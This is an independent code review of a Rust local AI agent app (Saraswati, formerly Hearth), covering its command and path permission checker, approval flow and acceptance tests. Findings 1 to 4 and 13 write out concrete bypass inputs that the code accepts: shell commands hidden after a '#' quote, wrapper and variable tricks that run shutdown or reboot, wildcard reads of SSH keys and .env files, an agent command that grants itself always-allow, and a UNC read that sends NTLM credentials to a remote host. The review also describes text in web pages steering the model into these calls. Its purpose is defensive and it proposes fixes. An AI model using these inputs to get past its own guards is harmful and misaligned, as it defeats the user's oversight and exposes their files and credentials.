# Review for the v1 gate

Independent read-only review of the Rust code against `BRIEF.md` sections 4 to 8. Nothing was
built, run or edited. Only gaps that affect correctness or safety are listed. Windows 10 is
treated as the only target machine; POSIX examples are given because the Rust has to stay
portable and the POSIX branch of the checker is compiled and tested.

**Names and paths.** The project was renamed from Hearth to Saraswati while this review ran. File
references below use the new paths (`crates/saraswati-core`, `crates/saraswati-server`,
`crates/saraswati-cli`, `crates/saraswati-mcp-test`; `bridges/sauron` keeps its path) and the new
names (`saraswati` binary, `~/.saraswati`, `SARASWATI_DATA_DIR`). The code was read under the old
names; the rename landed on disk at about 01:02 on 2026-12-14. Afterwards I checked the renamed
tree: `permissions.rs` has the same 1,917 lines with every cited function on the same line, and
every other file in scope has the same line count except `tools.rs` (4 lines longer, all after
the last line cited here) and `ops.rs` (7 lines longer; its one citation is updated). The
project folder itself is still `C:\Users\paras\hearth`.

**Version reviewed.** `crates/saraswati-core/src/permissions.rs` was judged as saved at
2026-12-14 00:52:40 (1,917 lines). That copy contains `powershell_text_reason`, `provider_drive`,
the stricter `looks_like_path`, the refusal of commands held in variables or produced by
substitution, and the test `hidden_commands_and_paths_are_refused`. Every input below was traced
against that copy, and none of them is contradicted by its tests. Holes that the earlier
1,720-line copy had and this copy closes are not reported. No other file in scope changed during
the review.

**Labels.** "Confirmed by reading" means the input was traced through the code and the code
accepts it. "Needs a test" means the code path is traced but the outcome depends on how
PowerShell, Windows or a runtime behaves, which was not run.

Short file names used below:

| Short name | Path |
|---|---|
| `permissions.rs`, `tools.rs`, `agent.rs`, `app.rs`, `mcp.rs`, `runtime.rs`, `store.rs`, `settings.rs`, `paths.rs` | `crates/saraswati-core/src/` |
| `ollama.rs`, `openai.rs`, `providers/mod.rs` | `crates/saraswati-core/src/providers/` |
| `routes.rs`, `lib.rs` | `crates/saraswati-server/src/` |
| `admin.rs`, `chat.rs`, `ops.rs` | `crates/saraswati-cli/src/` |
| `accept.sh` | `scripts/accept.sh` |

## Findings

### 1. Critical: a shell comment hides any command from the checker

- **Where:** `crates/saraswati-core/src/permissions.rs`, `split_segments`, lines 1298 to 1481.
  There is no case for `#`.
- **What:** the checker does not know that `#` starts a comment in PowerShell and in `sh`. A quote
  placed inside a comment opens a "string" for the checker that the shell never sees, so the next
  line is read as quoted text by the checker and as a command by the shell.
- **Input (Windows):** `run_command {"command": "echo ok # '\nshutdown -s -t 60 # '"}`
- **Trace:** `raw_text_reason` (1066) and `powershell_text_reason` (1121) find no marker.
  `split_segments` puts `#` in a word (default arm, 1475), then the single-quote arm (1302)
  swallows `\nshutdown -s -t 60 # ` as one literal word. One segment results:
  `[echo, ok, #, "\nshutdown -s -t 60 # "]`. `segment_reason` (235) sees the name `echo`; the
  quoted word is not an elevation word and `looks_like_path` (1196) returns false. Verdict: Ask.
  PowerShell runs line 2.
- **Also accepted the same way:** `echo ok # '\nsudo reboot # '` under the POSIX rules,
  `echo ok # '\nsaraswati config always-allow run_command # '` (the program changing its own
  permissions), and any read or write outside the allowed folders, for example
  `echo ok # '\nGet-Content C:\\Users\\paras\\Desktop\\notes.txt # '`.
- **Label:** confirmed by reading.
- **Smallest fix:** in `split_segments`, treat an unquoted `#` at the start of a word as a comment
  to the end of the line for PowerShell and POSIX, and refuse here-strings (`@'`, `@"`) and `--%`.
  The durable fix is in finding 2.

### 2. Critical: only the first word of a segment is checked against the deny lists

- **Where:** `crates/saraswati-core/src/permissions.rs`, `segment_reason`, lines 247 to 281;
  `WRAPPERS` at 747.
- **What:** wrappers are skipped one word at a time and the first word that is not a wrapper is
  taken as the command, including when it is an option or a number. Only the elevation list is
  checked on every word, and only when the word stands alone.
- **Inputs, all traced to Ask (confirmed by reading):**
  - `Start-Process -FilePath shutdown -ArgumentList '-s','-t','60'`. `start-process` is skipped,
    `-FilePath` becomes the command name. The same form runs `winget`, or
    `saraswati config always-allow run_command`.
  - `$c='winget install foo'; powershell -c $c`. The nested-shell check (314 to 346) inspects the
    text `$c`, not its value. The new variable rule at 262 applies to POSIX only.
  - `Start-Process cmd -Verb ('Run'+'As')`. The elevation word is built from two pieces.
  - `echo shutdown -s -t 60 | cmd` and, under the POSIX rules, `echo 'sudo reboot' | sh`. A shell
    with no `-c` is not inspected, and `'sudo reboot'` is one word, so it does not equal `sudo`.
  - `timeout 5 reboot`, `env -i reboot`, `nice -n 5 apt-get install x`. The wrapper's own argument
    becomes the command name.
  - `python -c "import os; os.system('shutdown -s -t 60')"`, `python3 -mhttp.server 8000` (the
    listener rule at 290 needs `-m` as a separate word), `find . -exec reboot ;`,
    `forfiles /c "shutdown -s -t 60"`.
  - A script saved with `write_file` (`x.ps1`, `x.bat`, `x.sh`) and started with
    `run_command .\x.ps1`. The script's contents are never checked.
  - `sp HKCU:Software\Microsoft\Windows\CurrentVersion\Run -Name x -Value calc.exe`. The alias
    `sp` is not on the list (`set-itemproperty` is), and `provider_drive` (1181) only matches
    `HKCU:\...` with a backslash after the colon. The Guard part is confirmed; that PowerShell
    accepts the path without the backslash needs a test.
- **Smallest fix:** fail closed. Allow a segment only when its command name is on an allow-list of
  known programs, and refuse variables, `(...)`, shells without an inspectable `-c` string,
  shells fed from a pipe, and interpreters with `-c` or `-e`. A deny-list over a general-purpose
  shell cannot be completed. If `run_command` must stay general, run it in an operating-system
  sandbox (restricted token and job object on Windows, bubblewrap on Linux) and treat the text
  check as a courtesy.

### 3. Critical: the folder boundary only applies to words that look like absolute paths

- **Where:** `crates/saraswati-core/src/permissions.rs`, `looks_like_path`, lines 1196 to 1259;
  the path loop at 350 to 374.
- **What:** a word is resolved against the allowed folders only if it starts with a drive, `\`,
  `~`, `..` or holds a variable. Relative words are never checked, and nothing stops a command
  from first moving the working directory with an expression or building a path from pieces.
- **Inputs, all traced to Ask (confirmed by reading):**
  - `cd (Split-Path (pwd)); Get-Content Desktop\notes.txt` reads from the home folder. From there
    `Get-Content .s*\id_e*` reads an SSH key: the wildcards avoid the `.ssh` and `id_ed25519`
    markers at 1068. `Set-Content .saraswati\mcp.jso? ...` rewrites the MCP configuration, which
    starts any program on the next launch, outside the Guard.
  - `Get-Content ('C' + ':\Users\paras\Desktop\notes.txt')` and
    `Get-Content ('{0}:\Users\paras\Desktop\notes.txt' -f 'C')`.
  - `Get-Content C:\Users\paras\Documents\.en?` or `Get-Content C:\Users\paras\Documents\proj\*`.
    `secret_reason` (679) is applied to the literal text, so a wildcard reads `.env` files inside
    an allowed folder.
- **Smallest fix:** resolve every word that is not an option as a path relative to the workspace.
  Refuse `cd`, `Set-Location` and `pushd` unless the argument is a literal path inside the allowed
  folders. Refuse `+` and `-f` between strings. Refuse wildcards, or expand them and check each
  match. The sandbox in finding 2 is the reliable version of all of this.

### 4. High: a UNC path makes the program contact another machine before any approval

- **Where:** `crates/saraswati-core/src/permissions.rs`, `resolve_path`, lines 397 to 404 (only
  `\\.\` and `\\?\` are refused) and 437 (`std::fs::canonicalize`). Reached from `check_read` at
  169, which `read_file`, `list_dir`, `search_files` and `open` call in `classify`
  (`crates/saraswati-core/src/tools.rs` 157, 235, 317, 645).
- **Input:** `read_file {"path": "\\\\203.0.113.9\\share\\x.txt"}`. This is an Auto-tier tool, so
  there is no approval card.
- **What:** `canonicalize` opens the path to resolve it, and retries on each parent folder. On
  Windows that starts an SMB session to the named host and offers the signed-in account's NTLM
  credentials. The verdict is then Never, but the connection has already been made. Text hidden in
  a web page or a file can make the model issue this call. `Tool::classify` is documented as
  having no side effects (`tools.rs` 52).
- **Label:** the code path is confirmed by reading; the credential offer needs a test.
- **Smallest fix:** in `resolve_path`, on Windows, refuse any input that starts with `\\` or `//`
  before the filesystem is touched.

### 5. High: "always allow" covers every future call of a tool, including `run_command`

- **Where:** `crates/saraswati-core/src/agent.rs` 727 (`is_always_allowed(&call.name)`) and 773
  to 777; `crates/saraswati-server/src/routes.rs` 921 to 936 and 1049 to 1065;
  `crates/saraswati-cli/src/admin.rs` 380 to 395.
- **What:** the mark is the tool name only. Any Ask-tier tool can be marked, from the approval
  card, the API or the CLI. Choosing "always" on a harmless `run_command` approves every later
  command with no card; with findings 1 to 3 that is unattended command execution driven by text
  in a file. `web_fetch` and `open` become an unattended way to send data out in a URL. The Sauron
  bridge exposes one tool, `sauron__run_action`, with the action as an argument
  (`bridges/sauron/src/main.rs` 92), so "always" on `sauron:reload` also approves `sys:lock`,
  `desk:close` and the other 70 actions. The brief asks for a specific action to be marked.
- **Label:** confirmed by reading.
- **Smallest fix:** refuse the mark for `run_command`, `write_file`, `open` and `web_fetch`. For
  `sauron__run_action`, key the mark on tool name plus action id.

### 6. Medium: regenerate and edit delete messages before the turn is known to be able to run

- **Where:** `crates/saraswati-server/src/routes.rs` 849 to 870 (`truncate_from`), then
  `crates/saraswati-core/src/agent.rs` 328 to 338, which can return before the new message is
  stored at 380.
- **Scenario:** the runtime is stopped, or the conversation's model was removed. The person clicks
  regenerate: the last reply is deleted, `resolve_model` fails, nothing replaces it. With
  edit-and-resend the edited message and everything after it is deleted and the new text is not
  saved.
- **Label:** confirmed by reading.
- **Smallest fix:** resolve and prepare the model before truncating, or move the truncation into
  `run_turn` after those steps and do it in one transaction with the append.

### 7. Medium: an oversized prompt that cannot be trimmed is sent without any notice

- **Where:** `crates/saraswati-core/src/agent.rs`, `fit_context` 185 to 232, the caller at 439 to
  448, `estimate_tokens` 158.
- **What:** when the latest turn alone exceeds the budget and has no long tool result, both loops
  exit with the estimate still above the budget. The event is sent only if something was dropped
  or shortened, so the request goes out and the runtime cuts it silently. The estimate is one
  token per three characters, which is about three times too low for Chinese, Japanese or Korean
  text, so such conversations are not trimmed in time either.
- **Scenario:** paste 60,000 characters into a model with a 16,384-token context.
- **Label:** the first part is confirmed by reading; the estimate for non-Latin text needs a test.
- **Smallest fix:** after `fit_context`, if `estimated_tokens` is above the budget, stop the turn
  with a clear error. After each reply, correct the estimate with the runtime's own
  `prompt_tokens`.

### 8. Medium: llama.cpp models are missing from `models list`, `models default` and check 12

- **Where:** `crates/saraswati-core/src/app.rs` 158 to 166 (`installed_models` asks providers
  only), `crates/saraswati-cli/src/admin.rs` 100 to 171, `scripts/accept.sh` 387 to 399.
- **What:** a GGUF registered for llama-server exists only in the `models` table. It appears in
  `saraswati models list` only while llama-server happens to be running, and
  `saraswati models default <name>` refuses it as "not installed". Check 12 takes its list of
  installed models from `models list`, so it can print PASS with no benchmark rows for the
  llama.cpp model. `bench --all` does include these models
  (`crates/saraswati-cli/src/ops.rs` 518).
- **Label:** confirmed by reading.
- **Smallest fix:** add stored models whose provider is `llamacpp` to `installed_models`, as
  `routes.rs` 378 to 413 already does for the API.

### 9. Medium: check 6 can pass with the wrong file count

- **Where:** `scripts/accept.sh` 197 to 209.
- **What:** the code word is `heron` plus a random number from 100 to 999, and the count test is
  `*3*`. An answer such as "2 files, the code word is heron431" passes. About 28 percent of the
  random numbers contain a 3.
- **Label:** confirmed by reading.
- **Smallest fix:** remove the code word from the answer before testing for the count, or use
  letters only in the code word.

### 10. Medium: check 7 never approves a waiting request

- **Where:** `scripts/accept.sh` 219 to 251.
- **What:** "with approval it writes" is tested with `--approve allow`, which takes the `cli-flag`
  path in `agent.rs` 729. The path a person uses (a request parks in `ApprovalBroker`, an answer
  arrives, the tool runs: `agent.rs` 763 to 778, `routes.rs` 921) is not exercised by checks 1 to
  12. The PASS message also says the audit log has a "denied" row, which is not asserted, and the
  model may not have called the tool in the denied run.
- **Label:** confirmed by reading.
- **Smallest fix:** start the server, post the turn, wait for the `tool_request` event, assert the
  file is absent, post `/api/approvals/<id>` with `allow: true`, assert the file exists. Assert
  the denied row.

### 11. Medium: approval requests are keyed by the runtime's tool-call id alone

- **Where:** `crates/saraswati-core/src/app.rs` 45 to 58, `agent.rs` 764,
  `crates/saraswati-server/src/routes.rs` 921 to 936; ids come from the runtime at
  `crates/saraswati-core/src/providers/ollama.rs` 219 to 224 and `providers/openai.rs` 157 to 161.
- **What:** two conversations waiting at once with the same call id share one slot. The second
  `register` replaces the first, and an "allow" clicked on one card resolves whichever request
  holds the slot, so a person can approve a call other than the one shown. Ids are random in
  current Ollama; some chat templates on llama-server let the model write the id.
- **Label:** the code is confirmed by reading; whether a runtime in use repeats ids needs a test.
- **Smallest fix:** generate a fresh UUID in `handle_call` for the approval and use it in the
  `tool_request` event and the route.

### 12. Medium: the `open` tool blocks runnable files by a list that has gaps

- **Where:** `crates/saraswati-core/src/tools.rs` 654 to 682.
- **What:** missing from the list: `.wsh`, `.vbe`, `.pyw`, `.msix`, `.appx`, `.appinstaller`,
  `.application`, `.msu`, `.scf`, `.settingcontent-ms`, `.diagcab`, `.chm`, and `.html`.
  `write_file` accepts any extension inside the workspace.
- **Scenario:** `write_file a.vbs`, then `write_file run.wsh` whose `[ScriptFile] Path=` names
  `a.vbs`, then `open run.wsh`. Three approvals, and the last card reads "opens a file or folder
  in its default app".
- **Label:** needs a test.
- **Smallest fix:** allow folders and a short list of document types (`txt`, `md`, `pdf`, `csv`,
  `json`, `log` and common image types) and refuse everything else.

### 13. Low: `run_command` reaches services on this machine that `web_fetch` refuses

- **Where:** `crates/saraswati-core/src/permissions.rs` 1198 (words that contain `://` are not
  checked).
- **Input:** `Invoke-WebRequest http://127.0.0.1:11434/api/delete -Method Delete -Body '{"model":"qwen3.5:9b-q4_K_M"}'`
  is Ask and deletes a model from Ollama. The program's own API still needs the token.
- **Label:** confirmed by reading.
- **Smallest fix:** apply `ip_is_public` and the host rules from `web_fetch` to any URL in a
  command.

### 14. Low: check 9 cannot fail on the injection itself

- **Where:** `scripts/accept.sh` 316 to 331.
- **What:** the turn runs with `--approve deny`, so "no command was allowed" holds whatever the
  model does. The check shows that the approval gate holds, which is the brief's principle; it
  says nothing about tool results being treated as data.
- **Smallest fix:** keep it, and add a line to the PASS message that the result was enforced by
  denial. Add a `--approve ask` variant that also asserts no write happened.

### 15. Low: smaller weaknesses in checks 4, 5, 6, 7 and 10

- Check 5 (`scripts/accept.sh` 176): "streams" is accepted with one content event. Require two or
  more. The restart test at 189 can match `HEARTH_OK` in the user's own stored prompt; test the
  assistant messages.
- Check 4: `gpu_percent` rounds (`crates/saraswati-core/src/providers/mod.rs` 223), so 99.5
  percent on the GPU counts as fully on the GPU. Compare `size_vram_bytes` with `size_bytes`. The
  check also adds a "Say OK." conversation to the real database on every run (`accept.sh` 135),
  although the header says real conversations are never touched.
- Checks 6, 7 and 10 retry the model once. The brief says not to special-case a check; record the
  reason in `DECISIONS.md` or remove the retry.

### 16. Low: a stale PID file can make the program stop a process it did not start

- **Where:** `crates/saraswati-core/src/runtime.rs` 152 to 169 and 320 to 346.
- **What:** ownership is "the PID in the file is alive and its name contains `ollama`". After a
  reboot or a crash the file stays, and another Ollama that receives the same PID would be killed
  with its children by `saraswati runtime stop`. This is unlikely, but the brief's rule is
  absolute.
- **Smallest fix:** store the process start time next to the PID and compare both.

### 17. Low: a turn that ends in the middle of several tool calls leaves calls without results

- **Where:** `crates/saraswati-core/src/agent.rs` 551 to 589.
- **What:** on stop, cancel or an error after the first of several calls, the stored assistant
  message lists calls that have no `tool` message. Later turns replay that history. Ollama accepts
  it; whether llama-server's chat templates do needs a test.
- **Smallest fix:** before leaving the loop, store a "not run" result for each remaining call.

### 18. Low: a tool schema that does not compile switches validation off

- **Where:** `crates/saraswati-core/src/agent.rs` 256 to 260. An MCP server with a malformed
  `inputSchema` gets its arguments unvalidated. Treat it as a failed call, or refuse to register
  the tool.

### 19. Low: reserved device names inside an allowed folder

- **Input:** `read_file {"path": "C:\\Users\\paras\\Documents\\CON"}`. If `canonicalize` fails
  for the device, `resolve_path` falls back to the parent plus the name
  (`crates/saraswati-core/src/permissions.rs` 445 to 451), the path counts as inside the folder,
  and `read_text` (`tools.rs` 187) blocks on the console. Needs a test. Refuse `CON`, `PRN`,
  `AUX`, `NUL`, `COM1` to `COM9` and `LPT1` to `LPT9` as a file-name stem.

### 20. Low: two server details

- `crates/saraswati-server/src/routes.rs` 845 and 884: the "already generating" test and the
  insert are separate lock scopes, so two simultaneous posts can both start a turn on one
  conversation.
- `crates/saraswati-server/src/lib.rs` 95 to 101: with remote access on, only the Tailscale IP is
  an accepted `Host`. The machine's MagicDNS name gets 403. This is safe but will look broken.

## The rename in progress

These are about the rename itself, read from `scripts/rename-project.mjs` and the state of the
disk at 01:01. They are not differences between the code and the brief.

### R1. Medium: the UI tests can end up running against the real data folder

- **Where:** `web/tests/backend.ts` 16 to 18 and 74 to 83. `web/` is on the script's skip list.
- **What:** the UI test backend isolates itself with `HEARTH_DATA_DIR` (it builds the name from
  `ENV_PREFIX = 'HEARTH'`) and starts `target/ui-test/hearth.exe`. A renamed binary reads
  `SARASWATI_DATA_DIR` only (`crates/saraswati-core/src/paths.rs` 11). If the binary path in that
  file is updated and the prefix is not, the tests run `models default`, `models set` and
  `config folders --read <sandbox> --write <out>` against `~/.saraswati`: the real default model,
  context setting and allowed folders are overwritten and test conversations land in the real
  database. The file was being edited at 01:00:40, so this may already be handled.
- **Label:** confirmed by reading the two files; the outcome depends on how `web/` is renamed.
- **Smallest fix:** change `ENV_PREFIX` and `BINARY` in the same edit, and make the test backend
  fail if the server reports a data folder other than its temporary one (`GET /api/settings`
  returns `paths.data_dir`).

### R2. Medium: existing data is under the old names and nothing moves it

- **Where:** `crates/saraswati-core/src/paths.rs` 17 to 19 and 46 to 48 after the rename;
  `scripts/rename-project.mjs` rewrites text and moves crate folders only.
- **What:** `~/.hearth` exists (`hearth.db`, `models`, `run`); `~/.saraswati` does not. After the
  rename the program opens `~/.saraswati/saraswati.db` and starts empty: conversations, settings,
  the access token, model registrations and every benchmark row are left behind (check 12 then
  fails), and the PID files in `~/.hearth/run` are no longer seen, so an Ollama that the old
  binary started is treated as "not started by us" and is never stopped. Moving the folder is not
  enough: the database file name changes too, its `-wal` and `-shm` files must move with it while
  no process has it open, and the llama.cpp model's absolute path stored in the `models` table
  still points into `~/.hearth/models/gguf`.
- **Label:** confirmed by reading and by listing the two folders.
- **Smallest fix:** stop the old server and runtimes first; then, on first start, if
  `~/.saraswati` is absent and `~/.hearth` exists, move the folder, rename the three database
  files, and rewrite stored paths that start with the old folder. Record it in `DECISIONS.md`.

### R3. Low: one literal from the brief is renamed

- The script protects `HEARTH_OK` but not `hearth_pwned`, which section 8 check 9 quotes
  literally. `scripts/accept.sh` 308 to 323 and the tests in `permissions.rs` will use
  `saraswati_pwned`. The check still tests the same thing; add the string to the protected list
  if the brief's wording is to be kept.

## Checked and found correctly implemented

- File tools (`read_file`, `list_dir`, `search_files`, `write_file`) canonicalize before checking.
  Junctions and symlinks, `..`, `~`, case, trailing dots and spaces, 8.3 names of existing files,
  `\\?\` and `\\.\` prefixes, drive-relative paths and alternate data streams are refused or
  resolved correctly. `write_file` checks again after creating folders. `search_files` checks
  every entry again.
- The program's data folder is off limits to the file tools, and secret names are refused inside
  allowed folders for those tools.
- `web_fetch`: scheme and credentials checked; loopback, private, link-local, carrier-grade NAT
  (Tailscale), unique-local and IPv4-mapped IPv6 addresses refused; decimal and hex IP forms are
  normalised by the URL parser; DNS is resolved once and the connection is pinned to the checked
  addresses; redirects are followed by hand with the same check on every hop; body size capped.
- `open` accepts only `http` and `https` URLs, and bare application names pass through the
  command deny-list.
- MCP tools are named `<server>__<tool>`, server names cannot contain `__`, and no built-in name
  contains `__`, so an MCP tool cannot replace a built-in. Every MCP tool is Ask tier. (Two
  servers named `a_` and `a` can still collide with each other, as `a_` + `b` and `a` + `_b`.)
- The Sauron bridge has a fixed table, a case-insensitive block list checked first, percent-encodes
  ids and queries, and never starts or stops Sauron.
- Agent loop: native tool calls only; JSON Schema validation with one repair attempt, then the
  failure is surfaced and the turn stops; step cap default 8, clamped to 32; identical calls
  detected; cancel during generation, approval and tool run; unanswered approval denied after the
  timeout (default 120 seconds); Never tier refused before any approval mode is consulted; tool
  results wrapped as data, and the system prompt says so.
- Audit: a row for every outcome (unknown, invalid, repeated, refused, denied, timeout, cancelled,
  allowed plus result summary) with time, conversation, tool, arguments, tier, decision and who
  decided.
- `run_command`: fixed working directory, cleared environment with a short pass-list, timeout
  clamped to 300 seconds, child killed on timeout or cancel, output truncated, verdict checked
  again at run time.
- Server: listens on 127.0.0.1, plus the Tailscale address only when remote access is on, never
  0.0.0.0. Bearer token, compared in constant time, on every `/api` route except `/api/health`.
  `Host` checked on every request. No CORS headers. A content security policy is set. The token is
  not returned by `/api/settings`. No route changes state without the token.
- Phase 4: streaming with cancellation and the partial reply kept; thinking stored separately and
  switchable from the CLI, per model and per turn; SQLite tables for conversations, messages,
  tool calls, audit, settings, benchmarks and jobs; `num_ctx` sent on every Ollama request; one
  model at a time; GGUF import for Ollama and llama-server; every CLI command in the brief exists.
- `saraswati models rm` removes Ollama's copy only through Ollama and never deletes a GGUF file
  the person imported for llama-server.
- Accept checks 1, 2, 3, 8, 10 and 11 test what section 8 states. Check 8 uses a deterministic
  call with approval given and a positive control. Check 11 skips only when `sauron.exe` is
  absent.

## Categories with nothing found

- No API route without token authentication, and no way for a web page to reach the API.
- No built-in tool that an MCP tool can shadow.
- No store corruption bug. The concerns are the delete-before-run order in finding 6 and the
  sequence numbering, which is not safe if the CLI and the server write to the same conversation
  at the same time.
